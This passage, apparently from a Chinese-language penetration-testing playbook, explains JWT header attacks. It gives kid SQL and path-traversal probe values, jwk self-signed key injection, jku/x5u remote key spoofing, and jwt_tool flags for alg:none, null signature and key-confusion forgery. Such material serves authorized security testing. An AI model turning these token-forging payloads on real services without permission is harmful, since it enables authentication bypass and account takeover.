- **kid 注入（关键 ID）**：header `kid` 直接进 SQL/文件路径/命令的旧实现——先探 `kid":"aaa'\"bbb"` 看报错；`kid` 指路径时试目录穿越读已知文件（`kid":"../../../../dev/null"` 令签名校验空成功类）。jwt_tool：改 header 后 `-X a`（alg 混淆全家）或 `-I -hc kid -hv "<值>"`。
- **jwk 注入（自签公钥）**：header 内嵌 `jwk` 且服务端信任它的实现——用 jwt_tool `-X i`（inject self-signed jwk into header），私钥自签即过。
- **jku/x5u 注入（远程拉 key）**：header `jku` 指向攻击者可控 URL 时——jwt_tool `-X s` + 自建 JWKS 端点（OOB 判活可配 burp Collaborator，见 `references/playbooks/oob-detection.md`）；服务端拉了 key 即回连可见。
- **爆炸类型速查（对齐 jwt_tool 源码）**：`-X a`=alg:none；`-X n`=null 签名（空签名）；`-X k`=key confusion（RS256→HS256 用公钥当 HMAC secret）；`-X i`=自签 jwk 注入；`-X s`=jku/x5u 远程拉 key。判据：改后 token 被接受=中；仅无报错≠中。
- 顺序建议：先 `-T`（tamper 交互模式）枚举可改 claim，再按 kid→jwk→jku→alg 逐族试；每族都要「改动被接受」的正面证据。

## 4. RELATED ROUTES

- XML parser attack depth: [xxe xml external entity](xxe-test.md)
- OAuth or OIDC SSO alternatives: [oauth oidc misconfiguration](oauth-jwt-test.md)
- Auth boundary issues after SSO: [authbypass authentication flaws](authbypass-test.md)
